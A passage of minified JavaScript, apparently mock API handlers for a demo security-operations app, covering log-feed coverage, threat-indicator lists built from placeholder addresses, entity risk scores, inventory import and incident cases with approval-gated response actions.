Date().toISOString(),r=R.days.filter(la(t.data)).filter(({state:e})=>e!==`archived`);return ua(t.data,e=>e.state===`restored`?{...e,until:n}:{...e,state:`archived`,until:null,problem:null}),r.length>0&&L({actor:M(),action:`events.release`,target:null,details:{...t.data,days:r.length}}),da(t.data)})]}var ma=new Set([`clamav`,`guacamole`,`vsftpd`]),ha=({logsource:e,supported:t})=>t&&e?.service!==void 0&&ma.has(e.service),ga=e=>({product:`windows`,category:e}),_a=e=>({product:`linux`,service:e}),va={rules:{enabled:3088,waiting:2540},techniques:{withRules:388,seen:214},feeds:[{feed:`windows_sysmon`,rules:2196,waiting:2196,techniques:151,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:ga(`process_creation`),rules:1368},{logsource:ga(`registry_set`),rules:222}]},{feed:`windows_security`,rules:1537,waiting:1368,techniques:96,arrives:!0,machines:{sending:2,without:0},missing:[{logsource:ga(`process_creation`),rules:1368}]},{feed:`windows_powershell`,rules:169,waiting:169,techniques:1,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:ga(`ps_script`),rules:169}]},{feed:`linux_sysmon`,rules:180,waiting:164,techniques:14,arrives:!1,machines:{sending:0,without:5},missing:[{logsource:{product:`linux`,category:`process_creation`},rules:143}]},{feed:`fortigate`,rules:83,waiting:83,techniques:9,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{category:`proxy`},rules:55}]},{feed:`m365`,rules:9,waiting:9,techniques:0,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{product:`m365`,service:`audit`},rules:9}]},{feed:`windows_channels`,rules:212,waiting:6,techniques:0,arrives:!0,machines:{sending:2,without:0},missing:[`applocker`,`dns-server`,`ldap`,`openssh`].map((e,t)=>({logsource:{product:`windows`,service:e},rules:t<2?2:1}))},{feed:`linux_logs`,rules:36,waiting:3,techniques:0,arrives:!0,machines:{sending:5,without:0},missing:[...ma].map(e=>({logsource:_a(e),rules:1}))},{feed:`web_access`,rules:91,waiting:0,techniques:0,arrives:!0,machines:{sending:1,without:0},missing:[]}],unknown:0},ya=864e5,z=e=>new Date(Date.now()+e*ya).toISOString(),ba=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,xa,Sa=10,Ca=(e,t,n=null)=>({kind:e,value:t,note:n,link:n===null?null:`https://lists.example/${encodeURIComponent(t)}`,addedAt:z(-3),expiresAt:null});function wa(e){let t=t=>e.filter(e=>e.kind===t).length;return{address:t(`address`),domain:t(`domain`),file:t(`file`),expired:0}}var Ta=(e,t,n,r)=>({has:n,list:{id:ba(e),name:t,origin:null,terms:null,enabled:!0,days:null,goodUntil:null,counts:wa(n),createdBy:k,createdAt:z(-40),broughtBy:k,broughtAt:z(-3),matches:0,lastMatchAt:null,lookBack:{state:`done`,from:z(-30),to:z(-3),doneFrom:z(-30),events:41212,found:0},...r}}),Ea=()=>[Ta(1,`Bots que prueban contraseñas`,[Ca(`address`,`203.0.113.0/24`,$r(`Botnet Sirena`,`<b>vieja</b>`)),Ca(`address`,`198.51.100.77`,`Escáner`),Ca(`domain`,`pagos-seguros.example`,`Phishing`),Ca(`file`,`44d88612fea8a8f36de82e1278abb02f`)],{origin:`https://lists.example/bots`,terms:`CC0`,days:7,goodUntil:z(4),matches:212,lastMatchAt:z(-.01)}),Ta(2,`Lista del año pasado`,[Ca(`domain`,`viejo.example`)],{days:30,broughtAt:z(-50),goodUntil:z(-20)}),Ta(3,`De un foro`,[Ca(`address`,`192.0.2.10`)],{matches:1e4,lastMatchAt:z(-.5),lookBack:{state:`too-many`,from:z(-30),to:z(-1),doneFrom:z(-2),events:90111,found:1e4}})],Da=()=>xa??=Ea(),Oa=(e,t)=>t.endsWith(`.0/24`)&&e.startsWith(t.slice(0,-4));function ka(e){return[...new Set(e)].flatMap(e=>Da().filter(({list:e})=>e.enabled&&(e.goodUntil??z(1))>z(0)).flatMap(({list:{id:t,name:n},has:r})=>r.filter(({kind:t,value:n})=>t===`address`&&(n===e||Oa(e,n))).map(r=>({...r,seen:e,list:{id:t,name:n}}))))}function Aa(e){let t=new Map,n=new Map;return e.split(`
`).forEach((e,r)=>{let[i=``,...a]=e.trim().split(/[\s,;]+/);if(i===``||i.startsWith(`#`))return;let o=/^[0-9a-f]{32}(?:[0-9a-f]{8}|[0-9a-f]{32})?$/i.test(i)?`file`:/^\d+\.\d+\.\d+\.\d+(?:\/\d+)?$/.test(i)?`address`:/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/i.test(i)?`domain`:void 0,s=i.includes(`://`)?`url`:o===void 0?`unknown`:/^(?:10|127|192\.168)\./.test(i)?`not-public`:/\/[0-7]$/.test(i)?`wide`:void 0;if(o!==void 0&&s===void 0){t.set(`${o} ${i}`,Ca(o,i.toLowerCase(),a.join(` `)||null));return}let c=n.get(s??`unknown`)??{code:s??`unknown`,lines:0,examples:[]};c.lines+=1,c.examples.length<5&&c.examples.push({line:r+1,value:i}),n.set(c.code,c)}),{has:[...t.values()],problems:[...n.values()]}}function ja(){let e=e=>{let t=_.safeParse(e);return t.success?Da().find(({list:e})=>e.id===t.data.id):void 0},t=()=>T(404,`There is no such list`),n=(e,t)=>Da().some(n=>n!==t&&n.list.name.toLowerCase()===e.toLowerCase());return[v.get(`/api/events/values`,({request:e})=>{let t=new URL(e.url).searchParams;if(t.get(`fields`)!==u.value)return;let n=Da().find(({list:e})=>t.get(`q`)===Zt(e.name)),r=n?.list.matches??0,i=(n?.has??[]).slice(0,3).flatMap(({value:e},t,{length:n})=>{let i=t===n-1?r:Math.ceil(r*.9);return r-=i,i===0?[]:[{value:e,events:i}]});return y.json({events:n?.list.matches??0,complete:!0,fields:[{field:u.value,events:n?.list.matches??0,different:i.length,values:i}]})}),v.get(`/api/indicators/lists`,()=>y.json({items:Da().map(({list:e})=>e).sort((e,t)=>e.name.localeCompare(t.name))})),v.post(`/api/indicators/lists`,async({request:e})=>{let t=i.safeParse(await O(e));if(!t.success)return E(t.error);if(n(t.data.name))return T(409,`Another list has that name`);Sa+=1;let r=Ta(Sa,t.data.name,[],{...t.data,createdAt:z(0),broughtAt:z(0),lookBack:null});return Da().push(r),L({actor:M(),action:`indicators.create`,target:r.list.name,details:{id:r.list.id}}),y.json(r.list,{status:201})}),v.patch(`/api/indicators/lists/:id`,async({params:r,request:i})=>{let a=e(r);if(a===void 0)return t();let o=rt.safeParse(await O(i));if(!o.success)return E(o.error);if(o.data.name!==void 0&&n(o.data.name,a))return T(409,`Another list has that name`);let s=Object.fromEntries(Object.entries(o.data).filter(([,e])=>e!==void 0));return a.list={...a.list,...s},L({actor:M(),action:`indicators.update`,target:a.list.name,details:{id:a.list.id,...s}}),y.json(a.list)}),v.delete(`/api/indicators/lists/:id`,({params:n})=>{let r=e(n);return r===void 0?t():(xa=Da().filter(e=>e!==r),L({actor:M(),action:`indicators.delete`,target:r.list.name,details:{id:r.list.id}}),new y(null,{status:204}))}),v.post(`/api/indicators/lists/:id/file`,async({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=pe.safeParse(D(r));if(!a.success)return E(a.error);let{has:o,problems:s}=Aa(await r.text()),c=new Set(i.has.map(({kind:e,value:t})=>`${e} ${t}`)),l=new Set(o.map(({kind:e,value:t})=>`${e} ${t}`)),u=a.data.mode===`add`?i.has.filter(({kind:e,value:t})=>!l.has(`${e} ${t}`)):[],{expired:d,...f}=wa(o),p=a.data.apply===`true`&&o.length>0,m={found:f,added:[...l].filter(e=>!c.has(e)).length,removed:a.data.mode===`add`?0:[...c].filter(e=>!l.has(e)).length,problems:s,applied:p};return p&&(i.has=[...u,...o],i.list={...i.list,counts:wa(i.has),broughtAt:z(0),goodUntil:i.list.days===null?null:z(i.list.days),lookBack:{state:`done`,from:z(-30),to:z(0),doneFrom:z(-30),events:41212,found:0}},L({actor:M(),action:`indicators.import`,target:i.list.name,details:{id:i.list.id,added:m.added}})),y.json(m)}),v.get(`/api/indicators/lists/:id/indicators`,({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=f.safeParse(D(r));if(!a.success)return E(a.error);let{q:o=``,kind:s,offset:c,limit:l}=a.data,u=i.has.filter(e=>e.value.startsWith(o.toLowerCase())&&(s===void 0||e.kind===s));return y.json({items:u.slice(c,c+l),total:u.length})})]}var Ma=864e5,Na=new Map([[`host db-01`,{name:`db-01`,importance:`critical`,owner:`Lucía Rojas`,note:$r(`Clientes y ventas`,w.img)}],[`host web-02`,{name:`web-02`,importance:`low`,owner:null,note:null}],[`user deploy`,{name:`deploy`,importance:`high`,owner:`Sistemas`,note:null}]]),Pa={name:`Ámbar (demo)`,url:null,builtAt:null},Fa=[[`203.0.113.`,`NL`],[`198.51.100.`,`DE`],[`192.0.2.`,`US`]];function Ia(e){let t=Fa.find(([t])=>e.startsWith(t))?.[1]??null;return t===null?{network:/^(?:10|192\.168)\./.test(e)?`private`:`public`,country:null}:{network:`public`,country:t}}var B=(e,t)=>`${e} ${t.toLowerCase()}`;function La({host:e,entities:t}){return[...(e===null?t.hosts:[e,...t.hosts]).map(e=>({kind:`host`,name:e})),...t.users.filter(e=>!xe(e)).map(e=>({kind:`user`,name:e})),...t.ips.map(e=>({kind:`address`,name:e}))]}var Ra=(e,t)=>We.find(({days:n})=>t-Date.parse(e.lastSeen)<=n*Ma)?.share??0;function za(e,t,n,r){let i=B(t,n);return e.alerts.filter(e=>e.status!==`closed`&&Ra(e,r)>0&&La(e).some(e=>B(e.kind,e.name)===i))}function Ba(e,t){let n=new Map;for(let r of e){let e=_t[r.level]*Ra(r,t),i=n.get(r.ruleId),a=i===void 0||e>i.points;n.set(r.ruleId,{ruleId:r.ruleId,ruleTitle:a?r.ruleTitle:i.ruleTitle,level:a?r.level:i.level,points:a?e:i.points,alerts:(i?.alerts??0)+1,lastSeen:i&&i.lastSeen>r.lastSeen?i.lastSeen:r.lastSeen})}return[...n.values()].sort((e,t)=>t.points-e.points)}var Va=({outcome:e,source:t})=>e===`success`&&!xt.includes(t);function Ha(e,t,n){let r=B(t,n),i=e.events.filter(e=>t===`host`?B(`host`,e.host)===r:t===`user`&&e.user!==void 0&&Va(e)&&B(`user`,e.user)===r).map(e=>e.ts).sort(),[a,o]=[i[0],i.at(-1)];return a===void 0||o===void 0?null:{first:a,last:o}}function Ua(e,t,n,r=Date.now()){let i=za(e,t,n,r),a=Ba(i,r),o=Na.get(B(t,n)),s=Ha(e,t,n),c=o?.importance??`normal`,u=a.reduce((e,{points:t})=>e+t,0),d=Math.round(u*Xe[c]);return{kind:t,name:o?.name??n,importance:c,owner:o?.owner??null,note:o?.note??null,stated:o!==void 0,knownSince:s?.first??null,lastSeenAt:s?.last??null,isNew:n===`backup2`,points:d,risk:l(d),openAlerts:i.length,lastAlertAt:i.map(({lastSeen:e})=>e).sort().at(-1)??null,topRule:a[0]?.ruleTitle??null,address:t===`address`?Ia(n):null}}function Wa(e,t){let n=[...new Map(La(t).map(e=>[B(e.kind,e.name),e])).values()].map(({kind:t,name:n})=>Ua(e,t,n));return{about:n,countries:n.some(({address:e})=>e?.country)?Pa:null}}function Ga(e,t){let n=new Map,r=e=>{n.has(e.toLowerCase())||n.set(e.toLowerCase(),e)};for(let[e,{name:n}]of Na)e.startsWith(`${t} `)&&r(n);for(let n of e.events)t===`host`&&r(n.host),t===`user`&&n.user&&Va(n)&&r(n.user);for(let n of e.alerts)for(let e of La(n))e.kind===t&&t!==`user`&&r(e.name);return[...n.values()].filter(e=>t!==`user`||!xe(e)).map(n=>Ua(e,t,n)).sort((e,t)=>t.points-e.points||e.name.localeCompare(t.name))}var Ka={equipo:`host`,usuario:`user`,direccion:`address`,baja:`low`,alta:`high`,critica:`critical`},qa=e=>e.trim().toLowerCase().normalize(`NFD`).replace(/\p{Mn}/gu,``),Ja=e=>Ka[qa(e)]??qa(e);function Ya(e){let t=e.split(`
`,1)[0]?.includes(`;`)?`;`:`,`,[n=[],...r]=e.split(/\r?\n/).map(e=>e.split(t)),i=[],a=[];return/^(?:kind|tipo)$/.test(qa(n[0]??``))?(r.forEach((e,t)=>{if(e.every(e=>e.trim()===``))return;let[n=``,r=``,o=``,s=``,c=``]=e,l=t+2,u=Ja(n),d=o.trim()===``?`normal`:Ja(o);u!==`host`&&u!==`user`&&u!==`address`?i.push({line:l,code:`kind`,value:n}):d in Xe?a.push({kind:u,name:r.trim(),importance:d,owner:s.trim()||null,note:c.trim()||null}):i.push({line:l,code:`importance`,value:o})}),{found:a,problems:i}):(i.push({line:1,code:`no-titles`,value:n.join(`, `).slice(0,80)}),{found:a,problems:i})}function Xa(e){return[v.get(`/api/entities`,({request:t})=>{let n=ut.safeParse(D(t));if(!n.success)return E(n.error);let{kind:r,q:i,show:a,offset:o,limit:s}=n.data,c=e(),l={host:Ga(c,`host`),user:Ga(c,`user`),address:Ga(c,`address`)},u=l[r].filter(({points:e,name:t,owner:n,note:r})=>(a===`all`||e>0)&&(!i||`${t} ${n??``} ${r??``}`.toLowerCase().includes(i.toLowerCase()))),d=e=>l[e].filter(({points:e})=>e>0).length,f={items:u.slice(o,o+s),total:u.length,atRisk:{host:d(`host`),user:d(`user`),address:d(`address`)},full:null,countries:r===`address`?Pa:null};return y.json(f)}),v.get(`/api/entities/:kind/:name`,({params:t})=>{let n=Le.safeParse(t);if(!n.success)return E(n.error);let{kind:r,name:i}=n.data,a=Date.now(),o=za(e(),r,i,a),s=Ua(e(),r,i,a),c={entity:s,reasons:Ba(o,a),alerts:o.slice(0,100),countries:s.address?.country?Pa:null,threats:r===`address`?ka([i]):[]};return y.json(c)}),v.patch(`/api/entities/:kind/:name`,async({params:t,request:n})=>{let r=Le.safeParse(t);if(!r.success)return E(r.error);let i=kt.safeParse(await O(n));if(!i.success)return E(i.error);let{kind:a,name:o}=r.data;if(a===`user`&&xe(o))return T(400,`Invalid path`);let s=B(a,o),c=Na.get(s)??{name:o,importance:`normal`,owner:null,note:null},{importance:l=c.importance,owner:u=c.owner,note:d=c.note}=i.data;return l===`normal`&&u===null&&d===null?Na.delete(s):Na.set(s,{name:c.name,importance:l,owner:u,note:d}),L({actor:M(),action:`entity.update`,target:o,details:{kind:a,importance:l,owner:u,note:d}}),y.json(Ua(e(),a,o))}),v.get(`/api/inventory`,()=>{let e=[...Na].map(([e,{name:t,importance:n,owner:r,note:i}])=>[e.split(` `,1)[0],t,n,r??``,i??``].join(`,`));return new y([`kind,name,importance,owner,note`,...e,``].join(`\r
`),{headers:{"Content-Type":`text/csv; charset=utf-8`}})}),v.post(`/api/inventory`,async({request:e})=>{let t=Ve.safeParse(await O(e));if(!t.success)return E(t.error);let{found:n,problems:r}=Ya(t.data.text),i=n.map(({kind:e,name:t})=>Na.get(B(e,t))),a=n.filter((e,t)=>{let n=i[t];return n?.importance===e.importance&&n.owner===e.owner&&n.note===e.note}).length,o=i.filter(e=>e===void 0).length,s=t.data.apply&&r.length===0;if(s){for(let{kind:e,...t}of n)Na.set(B(e,t.name),t);L({actor:M(),action:`entity.import`,target:null,details:{added:o,changed:n.length-o-a,rows:n.length}})}let c={added:o,changed:n.length-o-a,same:a,wrong:r.length,problems:r,applied:s};return y.json(c)})]}var Za=e=>new Date(Date.now()-e*24*60*60*1e3).toISOString(),Qa=`01930f6e-8a4b-7c2d-9e1f-ac7100000001`,$a=()=>[{id:Qa,name:`Block an address`,description:`The firewall drops what comes from it for a day, and then lets it in again.`,target:`address`,approvers:`other`,enabled:!0,host:`firewall.example.org`,lastRun:{at:Za(3),state:`done`},createdAt:Za(40),updatedAt:Za(40)},{id:`01930f6e-8a4b-7c2d-9e1f-ac7100000002`,name:`Disable a user`,description:`Closes the account in the directory and ends its sessions. Undo it there.`,target:`user`,approvers:`other`,enabled:!0,host:`directory.example.org`,lastRun:null,createdAt:Za(40),updatedAt:Za(12)}],eo=6e4,to=60*eo,no=e=>`01930f6e-8a4b-7c2d-9e1f-ca5e${e.toString(16).padStart(8,`0`)}`,ro,io=0,ao=null;function oo(){return io+=1,no(io)}function V(e,t,n=M(),r=new Date){e.entries.push({id:oo(),at:r.toISOString(),by:n,action:t}),e.updatedAt=r.toISOString()}function so(e,t,n,r=new Date){let i={id:oo(),number:Math.max(0,...e.map(({number:e})=>e))+1,title:t,ownerId:null,openedAt:r.toISOString(),openedBy:n,end:null,updatedAt:r.toISOString(),alertIds:new Set,entries:[],tasks:[],runs:[]};return e.push(i),i}var co=e=>({count:e.length,first:e.slice(0,20).map(({id:e,ruleTitle:t})=>({id:e,title:t}))}),lo=`203.0.113.77`,uo=`10.20.9.5`;function fo({alerts:e}){let t=[],n=oi.analyst,r=e=>wi().find(t=>t.username===e)?.id??null,i=t=>e.filter(({status:e,entities:n})=>e!==`new`&&n.ips.includes(t)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen)),a=(e,t)=>new Date(Date.parse(e?.firstSeen??new Date().toISOString())+t*eo),o=i(uo),s=a(o[0],35),c=so(t,`Something is trying every page of web-02`,k,s);c.ownerId=r(k),c.alertIds=new Set(o.map(({id:e})=>e)),V(c,{kind:`opened`,alerts:o.length},k,s);let l={by:k,resolution:`false_positive`,summary:`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`};c.end={...l,at:a(o[0],110).toISOString()};let{by:u,...d}=l;V(c,{kind:`closed`,...d,alerts:0},u,a(o[0],110));let[f,p]=i(lo),m=so(t,`Somebody got into bastion-01 as deploy`,k,a(f,20));return m.ownerId=r(n),m.alertIds=new Set([f,p].flatMap(e=>e?.id??[])),V(m,{kind:`opened`,alerts:1},k,a(f,20)),V(m,{kind:`owner`,from:k,to:n},k,a(f,21)),V(m,{kind:`comment`,text:`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`},n,a(f,75)),p&&V(m,{kind:`added`,alerts:co([p])},n,a(p,4)),V(m,{kind:`comment`,text:`The same address is on web-01 now. I am looking at what it left there.`},n,a(p,9)),po(m,n,a(f,22),a(p,12)),t}function po(e,t,n,r){let i=(e,r)=>({id:oo(),text:e,state:r===null?`open`:`done`,guide:null,index:null,addedAt:n.toISOString(),addedBy:t,endedAt:r?.at.toISOString()??null,endedBy:r===null?null:t,note:r?.note??null});e.tasks=[i(`Change the keys of deploy on every server that has them`,{at:r,note:`It had one on six servers. All of them are new.`}),i(`Look for the same address in the other servers, a week back`,null)];let[a]=$a().filter(({id:e})=>e===Qa);if(a===void 0)return;let{id:o,name:s,description:c,host:l,approvers:u}=a,d={id:oo(),action:{id:o,name:s,description:c,host:l,approvers:u},target:{kind:`address`,name:lo},reason:`It guessed the password of deploy, and hours later it came back through the web.`,state:`waiting`,askedAt:new Date(Date.now()-6*eo).toISOString(),askedBy:t,expiresAt:new Date(Date.now()-6*eo+24*to).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null};e.runs=[d];let{target:f,reason:p}=d;V(e,{kind:`asked`,run:d.id,action:s,target:f,reason:p},t,new Date(d.askedAt))}var H=e=>ro??=fo(e),mo=({id:e,number:t,title:n,end:r})=>({id:e,number:t,title:n,state:r===null?`open`:`closed`});function ho(e,t){let n=H(e).find(({alertIds:e})=>e.has(t));return n===void 0?null:mo(n)}var go=(e,{alertIds:t})=>e.alerts.filter(({id:e})=>t.has(e)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen));function _o(e,t){let n=go(e,t),r=n.map(({createdAt:e})=>e).toSorted();return{...mo(t),level:n.toSorted((e,t)=>Jt(t.level)-Jt(e.level))[0]?.level??null,owner:wi(!0).find(({id:e})=>e===t.ownerId)??null,alerts:n.length,openAlerts:n.filter(({status:e})=>e!==`closed`).length,firstAlertAt:r[0]??null,openedAt:t.openedAt,openedBy:t.openedBy,closedAt:t.end?.at??null,closedBy:t.end?.by??null,resolution:t.end?.resolution??null,summary:t.end?.summary??null,waitingActions:t.runs.filter(({state:e})=>e===`waiting`).length,updatedAt:t.updatedAt}}function vo(e,t){let n=({host:e,entities:{hosts:t,users:n,ips:r}})=>[...[e??[],t].flat().map(e=>`host ${e.toLowerCase()}`),...n.filter(e=>!xe(e)).map(e=>`user ${e.toLowerCase()}`),...r.map(e=>`address ${e}`)],r=new Set(n(t)),i=24*to;return Date.parse(e.firstSeen)<=Date.parse(t.lastSeen)+i&&Date.parse(t.firstSeen)<=Date.parse(e.lastSeen)+i&&n(e).some(e=>r.has(e))}var yo=(e,t)=>Jt(t.level)-Jt(e.level)||Date.parse(t.lastSeen)-Date.parse(e.lastSeen);function bo(e,t){let n=new Set(t.map(({id:e})=>e));return e.alerts.filter(({id:t,status:r})=>r!==`closed`&&!n.has(t)&&!ho(e,t)).filter(e=>t.some(t=>vo(e,t))).toSorted(yo).slice(0,50)}var xo=1500;function So(e){for(let t of e.runs){if(t.state!==`sending`||t.decidedAt===null)continue;let n=new Date(Date.parse(t.decidedAt)+xo);if(n.getTime()>Date.now())continue;t.state=`done`,t.endedAt=n.toISOString();let{id:r,action:i,target:a}=t;V(e,{kind:`ran`,run:r,action:i.name,target:a,state:`done`,error:null},`Ámbar`,n)}}function Co(e,t,n){let r=new Date().toISOString(),{id:i,action:a,target:o}=t;Object.assign(t,{state:`rejected`,decidedAt:r,decidedBy:M(),endedAt:r,note:n}),V(e,{kind:`rejected`,run:i,action:a.name,target:o,note:n})}function wo(e,t){let n=go(e,t);return So(t),{case:_o(e,t),alerts:n,entries:t.entries,near:t.end===null?bo(e,n):[],tasks:t.tasks.map(({index:e,...t})=>t),runs:t.runs.map(t=>{let{kind:r,name:i}=t.target,{importance:a,owner:o,address:s}=Ua(e,r,i);return{...t,named:n.some(({host:e,entities:t})=>(r===`address`?t.ips:r===`user`?t.users:[e??[],t.hosts].flat()).includes(i)),about:{importance:a,owner:o,address:s},signedIn:i===`192.0.2.10`?{people:2,lastAt:new Date().toISOString()}:null}}),writer:ao}}var To=(e,t)=>H(e).find(e=>e.id===t),Eo=e=>H(e).map(t=>_o(e,t));function Do(e,t){let n=H(e).find(e=>e.id===t);return n&&wo(e,n)}var U=(e,t=e)=>T(409,`Conflict`,`The case cannot be changed so`,[{path:e,message:t}]),Oo=()=>T(404,`Not Found`,`Case not found`),W=()=>T(401,`Unauthorized`,`Sign in to continue`);function ko(e,t,n){let r=H(e).filter(e=>e!==t&&n.some(t=>e.alertIds.has(t)));if(r.length>0)return U(`in-other-case`,r.map(({number:e})=>e).join(`, `));let i=e.alerts.filter(({id:e})=>n.includes(e)&&!t.alertIds.has(e));if(t.alertIds.size+i.length>500)return U(`too-many-alerts`);for(let e of i)t.alertIds.add(e.id),e.status===`new`&&(e.status=`acknowledged`);return i}var Ao=e=>{let t=e.toSorted((e,t)=>e-t),n=Math.floor(t.length/2);return t.length===0?null:t.length%2==1?t[n]??null:((t[n-1]??0)+(t[n]??0))/2};function jo(e){return async function(t,n,{schema:r,action:i,needs:a},o){if(!j())return W();let s=_.safeParse(t);if(!s.success)return E(s.error);let c=r.safeParse(await O(n));if(!c.success)return E(c.error);let l=e(),u=H(l).find(({id:e})=>e===s.data.id);if(u===void 0)return Oo();if(a!==void 0&&mo(u).state!==a)return U(a===`open`?`closed`:`not-closed`);let d=u.entries.length,f=await o(u,c.data,l);if(f)return f;if(u.entries.length>d){let{number:e}=u;L({actor:M(),action:i,target:u.id,details:{number:e}})}return y.json(wo(l,u))}}function Mo(t){let n=jo(t);return[v.get(`/api/cases`,({request:e})=>{if(!j())return W();let n=ze.safeParse(D(e));if(!n.success)return E(n.error);let{state:r,owner:i,q:a,cursor:o,limit:s}=n.data,c=t(),l=i===`me`?Ci()?.id:i===`nobody`?null:i,u=H(c).filter(e=>!r||r.includes(mo(e).state)).filter(e=>l===void 0||e.ownerId===l).filter(({title:e,number:t})=>(a?.toLowerCase().split(/\s+/)??[]).every(n=>e.toLowerCase().includes(n)||n.replace(`#`,``)===`${t}`)).filter(({number:e})=>o===void 0||e<Number(atob(o))).toSorted((e,t)=>t.number-e.number),d=u.slice(0,s),f=d.at(-1);return y.json({items:d.map(e=>_o(c,e)),nextCursor:u.length>s&&f?btoa(`${f.number}`).replace(/=+$/,``):null})}),v.post(`/api/cases`,async({request:e})=>{if(!j())return W();let n=Ie.safeParse(await O(e));if(!n.success)return E(n.error);let r=t(),i=H(r),{title:a,alertIds:o,ownerId:s=Ci()?.id??null}=n.data;if(s!==null&&!wi().some(({id:e})=>e===s))return U(`owner`);let c=so(i,a,M()),l=ko(r,c,o);return l instanceof Response?(i.pop(),l):(c.ownerId=s,V(c,{kind:`opened`,alerts:l.length}),L({actor:M(),action:`case.open`,target:c.id,details:{number:c.number,title:a,alerts:l.length}}),y.json(wo(r,c),{status:201}))}),v.get(`/api/cases/people`,()=>j()?y.json({items:wi()}):W()),v.get(`/api/cases/times`,()=>{if(!j())return W();let e=t(),n=H(e).map(t=>_o(e,t)),r=({openedAt:e,firstAlertAt:t})=>Math.min(Date.parse(e),Date.parse(t??e)),i=(e,t)=>(Date.parse(t)-r(e))/1e3,a=n.filter(({state:e})=>e===`open`),o={days:30,opened:n.length,closed:n.length-a.length,open:a.length,withoutOwner:a.filter(({owner:e})=>e===null).length,toOpen:Ao(n.map(e=>i(e,e.openedAt)).filter(e=>e>0)),toClose:Ao(n.flatMap(e=>e.closedAt===null?[]:[i(e,e.closedAt)]))};return y.json(o)}),v.get(`/api/cases/near`,({request:n})=>{if(!j())return W();let r=e.safeParse(D(n));if(!r.success)return E(r.error);let i=t(),a=i.alerts.find(({id:e})=>e===r.data.alert);return a?y.json({alerts:bo(i,[a]),cases:H(i).filter(({end:e})=>e===null).filter(e=>go(i,e).some(e=>vo(a,e))).toReversed().slice(0,5).map(mo)}):T(404,`Not Found`,`Alert not found`)}),v.get(`/api/cases/loose-alerts`,({request:e})=>{if(!j())return W();let n=gt.safeParse(D(e));if(!n.success)return E(n.error);let r=n.data.about?.toLowerCase()??``,i=t(),a=i.alerts.filter(({id:e,status:t})=>t!==`closed`&&!ho(i,e)).filter(({host:e,entities:{hosts:t,users:n,ips:i}})=>[e??``,...t,...n,...i].some(e=>e.toLowerCase().includes(r))).toSorted(yo).slice(0,50);return y.json({alerts:a})}),v.get(`/api/cases/:id`,({params:e})=>{if(!j())return W();let n=_.safeParse(e);if(!n.success)return E(n.error);let r=t(),i=H(r).find(({id:e})=>e===n.data.id);return i===void 0?Oo():y.json(wo(r,i))}),v.patch(`/api/cases/:id`,({params:e,request:t})=>n(e,t,{schema:nt,action:`case.update`,needs:`open`},(e,{title:t,ownerId:n})=>{let r=e=>wi(!0).find(t=>t.id===e)?.username??null;if(n&&!wi().some(({id:e})=>e===n))return U(`owner`);t!==void 0&&t!==e.title&&(V(e,{kind:`title`,from:e.title,to:t}),e.title=t),n!==void 0&&n!==e.ownerId&&(V(e,{kind:`owner`,from:r(e.ownerId),to:r(n)}),e.ownerId=n)})),v.post(`/api/cases/:id/alerts`,({params:e,request:t})=>n(e,t,{schema:ie,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=ko(n,e,t);if(r instanceof Response)return r;r.length>0&&V(e,{kind:`added`,alerts:co(r)})})),v.post(`/api/cases/:id/alerts/remove`,({params:e,request:t})=>n(e,t,{schema:ie,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=go(n,e).filter(({id:e})=>t.includes(e));for(let{id:t}of r)e.alertIds.delete(t);r.length>0&&V(e,{kind:`removed`,alerts:co(r)})})),v.post(`/api/cases/:id/comments`,({params:e,request:t})=>n(e,t,{schema:Me,action:`case.comment`},(e,{text:t})=>{V(e,{kind:`comment`,text:t})})),v.post(`/api/cases/:id/close`,({params:e,request:t})=>n(e,t,{schema:Pe,action:`case.close`,needs:`open`},(e,{resolution:t,summary:n,seen:r},i)=>{let a=go(i,e),o=e.entries.findIndex(({id:e})=>e===r),s=e.entries.slice(o+1).some(({by:e})=>e!==M());if(r!==void 0&&s)return U(`something-new`);if(t===`mistake`&&a.length>0)return U(`has-alerts`,`it has alerts, so it ends as they do`);let c=a.filter(({status:e})=>e!==`closed`);for(let e of c)Object.assign(e,{status:`closed`,resolution:t,note:e.note??n});let l=new Date;for(let t of e.runs.filter(({state:e})=>e===`waiting`))Co(e,t,null);e.end={at:l.toISOString(),by:M(),resolution:t,summary:n},V(e,{kind:`closed`,resolution:t,summary:n,alerts:c.length},void 0,l)})),v.post(`/api/cases/:id/reopen`,({params:e,request:t})=>n(e,t,{schema:Vt(),action:`case.reopen`,needs:`closed`},e=>{e.end=null,V(e,{kind:`reopened`})})),v.get(`/api/cases/:id/summary`,({params:e,request:n})=>{if(!j())return W();let r=ot.safeParse(D(n));if(!r.success)return E(r.error);let i=H(t()).find(({id:t})=>t===e.id);return i===void 0||ao===null?Oo():y.json(No(i,ao,r.data.written===!0))}),v.post(`/api/cases/:id/summary`,({params:e,request:t})=>n(e,t,{schema:ct,action:`case.summary`},(e,{written:t,sha256:n,lang:r})=>{if(ao===null)return Oo();if(n!==No(e,ao,t).sha256)return U(`other-facts`);let{host:i,model:a}=ao;V(e,{kind:`summary`,text:`Somebody guessed a password and got in.

